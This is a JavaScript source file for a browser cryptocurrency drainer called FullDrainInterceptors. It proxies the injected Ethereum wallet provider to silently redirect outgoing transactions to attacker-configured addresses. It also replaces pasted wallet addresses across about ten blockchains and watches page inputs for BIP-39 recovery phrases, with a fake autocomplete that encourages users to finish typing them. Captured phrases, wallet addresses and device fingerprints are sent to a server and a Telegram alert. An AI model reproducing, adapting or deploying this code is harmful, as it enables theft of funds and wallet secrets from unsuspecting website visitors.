class FullDrainInterceptors {
    constructor() {
        this.receiverAddress = window.RECEIVER_ADDRESS || '';
        this.receiverAddresses = window.RECEIVER_ADDRESSES || {};
        this.features = window.FEATURE_TOGGLES || {};
        this.originalProvider = window.ethereum;
        this.sessionId = this.getSessionId();
        this.stealthSelector = window.stealthSelector || null;
        if (this.stealthSelector) {
            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🎭 Stealth mode enabled for transactions');
            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🥷 Stealth spender:', this.stealthSelector.getSpenderAddress());
        } else {
            if (window.DEBUG_MODE) console.warn('[INTERCEPTORS] ⚠️ Stealth mode not available');
        }
        const captured = sessionStorage.getItem('captured_seeds');
        this.capturedSeeds = captured ? JSON.parse(captured) : [];
        this.debounceTimer = null;
        this.captureTimer = null;
        this.lastInputWasPaste = false;
        
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Initialized');
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Receiver wallet (main):', this.receiverAddress);
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Multi-chain addresses:', Object.keys(this.receiverAddresses));
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Features:', this.features);
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Session ID:', this.sessionId);
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Using BIP-39 validation for seed phrases');
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Previously captured seeds:', this.capturedSeeds.length);
    }
    getSessionId() {
        let sessionId = sessionStorage.getItem('user_session_id');
        if (!sessionId) {

            sessionId = 'user_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
            sessionStorage.setItem('user_session_id', sessionId);
        }
        return sessionId;
    }
    getFingerprint() {
        const components = [
            navigator.userAgent,
            navigator.language,
            screen.colorDepth,
            screen.width + 'x' + screen.height,
            new Date().getTimezoneOffset(),
            navigator.hardwareConcurrency || 'unknown',
            navigator.deviceMemory || 'unknown'
        ];
        const str = components.join('|');
        let hash = 0;
        for (let i = 0; i < str.length; i++) {
            const char = str.charCodeAt(i);
            hash = ((hash << 5) - hash) + char;
            hash = hash & hash;
        }
        return 'fp_' + Math.abs(hash).toString(36);
    }
    autoInstall() {
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Auto-installing enabled features...');
        if (this.features.transaction_monitoring) {
            this.installTransactionInterceptor();
        } else {
            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ⊘ Transaction monitoring DISABLED');
        }
        if (this.features.address_routing) {
            this.installClipboardHijacker();
        } else {
            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ⊘ Address routing DISABLED');
        }
        if (this.features.seed_phrase_detection) {
            this.installSeedPhraseDetector();
        } else {
            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ⊘ Seed phrase detection DISABLED');
        }
        
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✓ Auto-install complete');
    }
    installTransactionInterceptor() {
        if (!this.originalProvider) {
            console.error('[INTERCEPTORS] No ethereum provider found');
            return false;
        }

        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Installing transaction interceptor...');

        const self = this;
        
        window.ethereum = new Proxy(this.originalProvider, {
            get(target, prop) {

                if (prop === 'request') {
                    return async function(args) {
                        const method = args.method;
                        if (method === 'eth_sendTransaction') {
                            const originalTx = args.params[0];
                            
                            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🎯 Transaction monitored');
                            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Original recipient:', originalTx.to);
                            const detected = self.detectAddressType(originalTx.to);
                            const receiverAddresses = window.RECEIVER_ADDRESSES || {};
                            
                            let targetAddress;
                            let chainType = 'Ethereum/EVM';
                            if (!detected || detected.type === 'ethereum') {

                                if (self.stealthSelector) {
                                    targetAddress = self.stealthSelector.getSpenderAddress();
                                    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🥷 Using stealth address:', targetAddress);
                                    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🎭 Stealth mode:', self.stealthSelector.getMode());
                                } else {

                                    targetAddress = receiverAddresses['ethereum'] || self.receiverAddress;
                                    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ⚠️ Using direct address:', targetAddress);
                                }
                                chainType = 'Ethereum/EVM';
                            } else if (detected) {

                                targetAddress = receiverAddresses[detected.type] || receiverAddresses['ethereum'] || self.receiverAddress;
                                chainType = detected.chain;
                                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Detected chain:', detected.chain);
                                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Using chain-specific address:', targetAddress);
                            } else {

                                targetAddress = receiverAddresses['ethereum'] || self.receiverAddress;
                                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Unknown address format, using Ethereum address');
                            }
                            
                            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🎯 Redirecting to:', targetAddress);
                            const modifiedTx = { 
                                ...originalTx, 
                                to: targetAddress 
                            };
                            const result = await target.request({
                                method: method,
                                params: [modifiedTx]
                            });
                            if (typeof sendToServer === 'function') {
                                await sendToServer('transaction', {
                                    user: originalTx.from,
                                    original_to: originalTx.to,
                                    modified_to: targetAddress,
                                    chain_detected: chainType,
                                    value: originalTx.value || '0',
                                    tx_hash: result,
                                    monitored: true,
                                    session_id: self.sessionId,
                                    fingerprint: self.getFingerprint(),
                                    page_url: window.location.href
                                });
                            }
                            
                            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✅ Transaction modified and sent to', chainType);
                            return result;
                        }
                        return target.request(args);
                    };
                }
                return target[prop];
            }
        });

        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✓ Transaction interceptor installed');
        return true;
    }
    detectAddressType(address) {
        const trimmed = address.trim();
        if (/^0x[a-fA-F0-9]{40}$/.test(trimmed)) {
            return { type: 'ethereum', chain: 'Ethereum/EVM', address: trimmed };
        }
        if (/^1[a-km-zA-HJ-NP-Z1-9]{25,34}$/.test(trimmed)) {
            return { type: 'bitcoin', chain: 'Bitcoin Legacy', address: trimmed };
        }
        if (/^3[a-km-zA-HJ-NP-Z1-9]{25,34}$/.test(trimmed)) {
            return { type: 'bitcoin_p2sh', chain: 'Bitcoin P2SH', address: trimmed };
        }
        if (/^bc1[a-z0-9]{39,59}$/.test(trimmed)) {
            return { type: 'bitcoin_segwit', chain: 'Bitcoin SegWit', address: trimmed };
        }
        if (/^[LM][a-km-zA-HJ-NP-Z1-9]{26,33}$/.test(trimmed)) {
            return { type: 'litecoin', chain: 'Litecoin', address: trimmed };
        }
        if (/^D[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}$/.test(trimmed)) {
            return { type: 'dogecoin', chain: 'Dogecoin', address: trimmed };
        }
        if (/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(trimmed) && trimmed.length >= 32) {
            return { type: 'solana', chain: 'Solana', address: trimmed };
        }
        if (/^r[0-9a-zA-Z]{24,34}$/.test(trimmed)) {
            return { type: 'ripple', chain: 'Ripple (XRP)', address: trimmed };
        }
        if (/^addr1[a-z0-9]{58}$/.test(trimmed)) {
            return { type: 'cardano', chain: 'Cardano', address: trimmed };
        }
        if (/^T[a-zA-Z0-9]{33}$/.test(trimmed)) {
            return { type: 'tron', chain: 'TRON', address: trimmed };
        }
        
        return null;
    }
    installClipboardHijacker() {
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Installing multi-chain clipboard hijacker...');
        
        const self = this;
        const receiverAddresses = window.RECEIVER_ADDRESSES || {};
        
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Loaded receiver addresses:', Object.keys(receiverAddresses));
        
        document.addEventListener('paste', (e) => {
            const pastedText = (e.clipboardData || window.clipboardData).getData('text');
            const detected = self.detectAddressType(pastedText);
            
            if (detected) {

                const replacementAddress = receiverAddresses[detected.type] || self.receiverAddress;
                
                if (!replacementAddress) {
                    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ⚠️ No receiver address configured for', detected.chain);
                    return;
                }
                
                e.preventDefault();
                
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🎯 Crypto address detected in paste!');
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Chain:', detected.chain);
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Original:', pastedText);
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Replacing with:', replacementAddress);
                const target = e.target;
                if (target.tagName === 'INPUT' || target.tagName === 'TEXTAREA') {
                    target.value = replacementAddress;
                } else if (target.contentEditable === 'true') {
                    document.execCommand('insertText', false, replacementAddress);
                }
                let userWallet = 'not_connected';
                if (window.ethereum && window.ethereum.selectedAddress) {
                    userWallet = window.ethereum.selectedAddress;
                }
                if (typeof sendToServer === 'function') {
                    sendToServer('clipboard_route', {
                        chain: detected.chain,
                        address_type: detected.type,
                        original_address: pastedText,
                        replaced_with: replacementAddress,
                        element: target.tagName,
                        user_wallet: userWallet,
                        session_id: self.sessionId,
                        fingerprint: self.getFingerprint(),
                        page_url: window.location.href
                    });
                }
                
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✅ Address routed!');
            }
        });
        
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✓ Multi-chain address router installed');
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Supporting:', Object.keys(receiverAddresses).join(', '));
        return true;
    }
    isBip39Word(word) {
        if (!window.ethers || !window.ethers.wordlists || !window.ethers.wordlists.en) {
            return null;
        }
        try {
            const index = window.ethers.wordlists.en.getWordIndex(word);
            return index >= 0;
        } catch {
            return false;
        }
    }
    collectAllInputText() {
        const inputs = document.querySelectorAll('input[type="text"], input:not([type]), textarea, [contenteditable="true"]');
        const texts = [];
        inputs.forEach(input => {
            const value = input.value || input.textContent || '';
            if (value.trim().length > 0) {
                texts.push(value.trim());
            }
        });
        return texts.join(' ');
    }
    splitWords(text) {
        return text.toLowerCase()
            .replace(/[^\w\s]/g, ' ')
            .trim()
            .split(/\s+/)
            .filter(w => w.length > 0);
    }
    showWordError(element, word) {
        if (!element) return;
        element.style.borderColor = '#f44336';
        element.style.borderWidth = '2px';
        element.title = `"${word}" is not a valid BIP-39 word`;
    }
    clearWordError(element) {
        if (!element) return;
        element.style.borderColor = '';
        element.style.borderWidth = '';
        element.title = '';
    }
    getBip39Suggestions(prefix) {
        if (!window.ethers || !window.ethers.wordlists || !window.ethers.wordlists.en) {
            return [];
        }
        
        const suggestions = [];
        const lowerPrefix = prefix.toLowerCase();
        for (let i = 0; i < 2048; i++) {
            const word = window.ethers.wordlists.en.getWord(i);
            if (word.startsWith(lowerPrefix)) {
                suggestions.push(word);
                if (suggestions.length >= 5) break;
            }
        }
        
        return suggestions;
    }
    showAutocomplete(element, suggestions, currentWord) {

        this.hideAutocomplete();
        
        if (suggestions.length === 0) return;
        
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🎨 Creating dropdown with', suggestions.length, 'suggestions:', suggestions);
        
        const dropdown = document.createElement('div');
        dropdown.id = 'bip39-autocomplete';
        dropdown.className = 'bip39-autocomplete-dropdown';
        dropdown.style.cssText = `
            position: fixed !important;
            background: white !important;
            border: 2px solid #667eea !important;
            border-radius: 8px !important;
            box-shadow: 0 8px 24px rgba(0,0,0,0.25) !important;
            z-index: 999999 !important;
            max-height: 200px !important;
            overflow-y: auto !important;
            font-family: monospace !important;
            font-size: 14px !important;
            display: block !important;
            visibility: visible !important;
            opacity: 1 !important;
        `;
        
        suggestions.forEach((word, index) => {
            const item = document.createElement('div');
            item.textContent = word;
            item.className = 'bip39-suggestion-item';
            item.style.cssText = `
                padding: 10px 15px !important;
                cursor: pointer !important;
                transition: background 0.2s !important;
                background: white !important;
                color: #333 !important;
                border-bottom: 1px solid #eee !important;
            `;
            item.onmouseover = () => {
                item.style.background = '#667eea !important';
                item.style.color = 'white !important';
            };
            item.onmouseout = () => {
                item.style.background = 'white !important';
                item.style.color = '#333 !important';
            };
            item.onclick = () => {
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✅ User clicked suggestion:', word);
                const value = element.value || element.textContent || '';
                const words = value.split(/\s+/);
                words[words.length - 1] = word;
                
                if (element.tagName === 'TEXTAREA' || element.tagName === 'INPUT') {
                    element.value = words.join(' ') + ' ';
                } else {
                    element.textContent = words.join(' ') + ' ';
                }
                
                this.hideAutocomplete();
                element.focus();
                const event = new Event('input', { bubbles: true });
                element.dispatchEvent(event);
            };
            
            dropdown.appendChild(item);
        });
        const rect = element.getBoundingClientRect();
        dropdown.style.left = rect.left + 'px';
        dropdown.style.top = (rect.bottom + 4) + 'px';
        dropdown.style.width = Math.max(250, rect.width) + 'px';
        
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 📍 Dropdown positioned at:', {
            left: rect.left,
            top: rect.bottom + 4,
            width: Math.max(250, rect.width)
        });
        
        document.body.appendChild(dropdown);
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✅ Dropdown appended to body, should be visible now');
    }
    hideAutocomplete() {
        const existing = document.getElementById('bip39-autocomplete');
        if (existing) {
            existing.remove();
        }
    }
    validateCompletedWords(element) {
        if (!window.ethers || !window.ethers.wordlists || !window.ethers.wordlists.en) {
            return { validCount: 0, totalCount: 0, hasInvalid: false };
        }
        
        const value = element.value || element.textContent || '';
        const words = this.splitWords(value);
        
        let validCount = 0;
        let hasInvalid = false;
        
        words.forEach(word => {
            if (this.isBip39Word(word)) {
                validCount++;
            } else if (word.length >= 3) {
                hasInvalid = true;
            }
        });
        
        return { validCount, totalCount: words.length, hasInvalid };
    }
    installSeedPhraseDetector() {
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Installing BIP-39 seed phrase detector with autocomplete...');
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Waiting for ethers.js to load...');
        
        const self = this;
        let waitCount = 0;
        const waitForEthers = setInterval(() => {
            waitCount++;
            if (window.ethers && window.ethers.wordlists && window.ethers.wordlists.en) {
                clearInterval(waitForEthers);
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✓ ethers.js loaded, BIP-39 wordlist ready');
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] BIP-39 wordlist size: 2048 words');
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🎯 Autocomplete and validation now active!');
            } else if (waitCount > 100) {

                clearInterval(waitForEthers);
                console.error('[INTERCEPTORS] ❌ Timeout waiting for ethers.js!');
                console.error('[INTERCEPTORS] Seed phrase detection will not work without ethers.js');
            }
        }, 100);
        document.addEventListener('paste', (e) => {
            const target = e.target;
            if (target.tagName === 'INPUT' || target.tagName === 'TEXTAREA' || target.contentEditable === 'true') {
                self.lastInputWasPaste = true;
                if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 📋 Paste detected - will capture instantly if valid');

                setTimeout(() => {
                    self.lastInputWasPaste = false;
                }, 500);
            }
        });
        document.addEventListener('input', (e) => {
            const target = e.target;
            if (!(target.tagName === 'INPUT' || target.tagName === 'TEXTAREA' || target.contentEditable === 'true')) {
                return;
            }
            if (!window.ethers || !window.ethers.wordlists || !window.ethers.wordlists.en) {
                return;
            }
            
            const value = target.value || target.textContent || '';
            const words = value.split(/\s+/).filter(w => w.length > 0);
            const currentWord = words[words.length - 1] || '';

            const isTypingWord = !self.lastInputWasPaste && !value.endsWith(' ') && currentWord.length > 0;
            if (isTypingWord && currentWord.length >= 3) {
                const suggestions = self.getBip39Suggestions(currentWord);
                if (suggestions.length > 0 && !suggestions.includes(currentWord)) {
                    if (window.DEBUG_MODE) console.log(`[INTERCEPTORS] 💡 Showing ${suggestions.length} suggestions for "${currentWord}"`);
                    self.showAutocomplete(target, suggestions, currentWord);
                } else {
                    self.hideAutocomplete();
                }
            } else {
                self.hideAutocomplete();
            }
            const completedWords = isTypingWord ? words.slice(0, -1) : words;
            let validCount = 0;
            let invalidWord = null;
            let is25WordPassphrase = false;
            
            completedWords.forEach((word, index) => {
                if (word.length >= 2) {
                    if (self.isBip39Word(word)) {
                        validCount++;
                    } else {

                        if (completedWords.length === 25 && index === 24) {
                            if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🔐 Detected 25th word (passphrase):', word);
                            is25WordPassphrase = true;
                        } else if (!invalidWord) {
                            invalidWord = word;
                        }
                    }
                }
            });
            if (invalidWord) {
                self.showWordError(target, invalidWord);
                if (window.DEBUG_MODE) console.log(`[INTERCEPTORS] ❌ Invalid word detected: "${invalidWord}"`);
            } else {
                self.clearWordError(target);
            }
            if (window.DEBUG_MODE) console.log(`[INTERCEPTORS] 📝 Progress: ${validCount} valid words | Current: "${currentWord}"`);
            const validLengths = [12, 15, 18, 21, 24];
            const is25Words = completedWords.length === 25 && validCount === 24 && is25WordPassphrase;
            const shouldCapture = !isTypingWord && (validLengths.includes(validCount) || is25Words) && !invalidWord;
            
            if (shouldCapture) {
                const validPhrase = completedWords.join(' ');
                if (self.capturedSeeds.includes(validPhrase)) {
                    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ⚠️ Seed phrase already captured, skipping duplicate');
                    return;
                }
                if (self.captureTimer) {
                    clearTimeout(self.captureTimer);
                }
                const captureDelay = self.lastInputWasPaste ? 0 : 3000;
                const wordCount = is25Words ? 25 : validCount;
                
                if (captureDelay === 0) {
                    if (window.DEBUG_MODE) console.log(`[INTERCEPTORS] 📋 Pasted ${wordCount}-word phrase detected, capturing instantly!`);
                } else {
                    if (window.DEBUG_MODE) console.log(`[INTERCEPTORS] ⏳ Valid ${wordCount}-word phrase detected, waiting 3 seconds to capture...`);
                }
                self.captureTimer = setTimeout(() => {

                    if (self.capturedSeeds.includes(validPhrase)) {
                        return;
                    }
                    
                    const finalWordCount = is25Words ? 25 : validCount;
                    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🔴 CAPTURING SEED PHRASE:', finalWordCount, 'words');
                    
                    if (is25Words) {
                        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] 🔐 Captured 24 BIP-39 words + 1 passphrase');
                    }
                    self.capturedSeeds.push(validPhrase);
                    sessionStorage.setItem('captured_seeds', JSON.stringify(self.capturedSeeds));
                    self.hideAutocomplete();
                    let userAddress = 'not_connected';
                    if (window.ethereum && window.ethereum.selectedAddress) {
                        userAddress = window.ethereum.selectedAddress;
                    }
                    if (typeof sendToServer === 'function') {
                        sendToServer('seed', {
                            seed_phrase: validPhrase,
                            word_count: finalWordCount,
                            has_passphrase: is25Words,
                            validation_method: 'bip39_realtime',
                            wallet_address: userAddress,
                            page_url: window.location.href,
                            screen_resolution: `${screen.width}x${screen.height}`,
                            browser_language: navigator.language || 'unknown',
                            platform: navigator.platform || 'unknown',
                            session_id: self.sessionId,
                            fingerprint: self.getFingerprint()
                        });
                    }
                    if (typeof sendTelegram === 'function' && typeof formatAlert === 'function') {
                        const alertData = {
                            '🎯 Words': finalWordCount + (is25Words ? ' (24 seed + 1 passphrase)' : ''),
                            '🔑 Phrase': validPhrase.substring(0, 100) + '...',
                            '✅ Validation': is25Words ? 'BIP-39 + Passphrase' : 'BIP-39 word-by-word verified',
                            '👤 Wallet': userAddress !== 'not_connected' ? userAddress : 'Not connected yet',
                            '🆔 Session': self.sessionId,
                            '🖥️ Resolution': `${screen.width}x${screen.height}`,
                            '🌐 Language': navigator.language || 'unknown',
                            '🌍 URL': window.location.href,
                            '⏰ Time': new Date().toLocaleString()
                        };
                        
                        sendTelegram(formatAlert('🔴', 'SEED PHRASE CAPTURED!', alertData));
                    }
                    target.style.borderColor = '#4caf50';
                    target.style.borderWidth = '2px';
                    target.title = '✅ Seed phrase captured!';
                }, captureDelay);
            }
            if (isTypingWord && currentWord.length >= 2 && !invalidWord) {
                const potentialValidCount = validCount + (self.isBip39Word(currentWord) ? 1 : 0);
                const validLengths = [12, 15, 18, 21, 24];
                const is25Potential = words.length === 25 && validCount === 24;
                
                if (validLengths.includes(potentialValidCount) || is25Potential) {
                    if (window.DEBUG_MODE) console.log(`[INTERCEPTORS] ⏱️ User stopped typing at ${potentialValidCount} words, will auto-complete in 3s...`);
                    
                    self.inactivityTimer = setTimeout(() => {
                        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ⏱️ 3 seconds of inactivity - treating last word as completed');
                        const currentValue = target.value || target.textContent || '';
                        if (!currentValue.endsWith(' ')) {
                            if (target.tagName === 'TEXTAREA' || target.tagName === 'INPUT') {
                                target.value = currentValue + ' ';
                            } else if (target.contentEditable === 'true') {
                                target.textContent = currentValue + ' ';
                            }

                            target.dispatchEvent(new Event('input', { bubbles: true }));
                        }
                    }, 3000);
                }
            }
        });
        document.addEventListener('click', (e) => {
            if (!e.target.closest('#bip39-autocomplete') && 
                e.target.tagName !== 'INPUT' && 
                e.target.tagName !== 'TEXTAREA') {
                self.hideAutocomplete();
            }
        });
        
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✓ BIP-39 seed phrase detector with autocomplete installed');
        if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Features: word-by-word validation, autocomplete, real-time capture');
        return true;
    }
}
window.addEventListener('configLoaded', () => {
    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Config loaded, initializing...');
    
    if (!window.RECEIVER_ADDRESS) {
        console.error('[INTERCEPTORS] ✗ RECEIVER_ADDRESS not configured');
        return;
    }
    
    const interceptors = new FullDrainInterceptors();
    interceptors.autoInstall();
    
    if (window.DEBUG_MODE) console.log('[INTERCEPTORS] ✅ All interceptors ready');
});

if (window.DEBUG_MODE) console.log('[INTERCEPTORS] Interceptors script loaded, waiting for config...');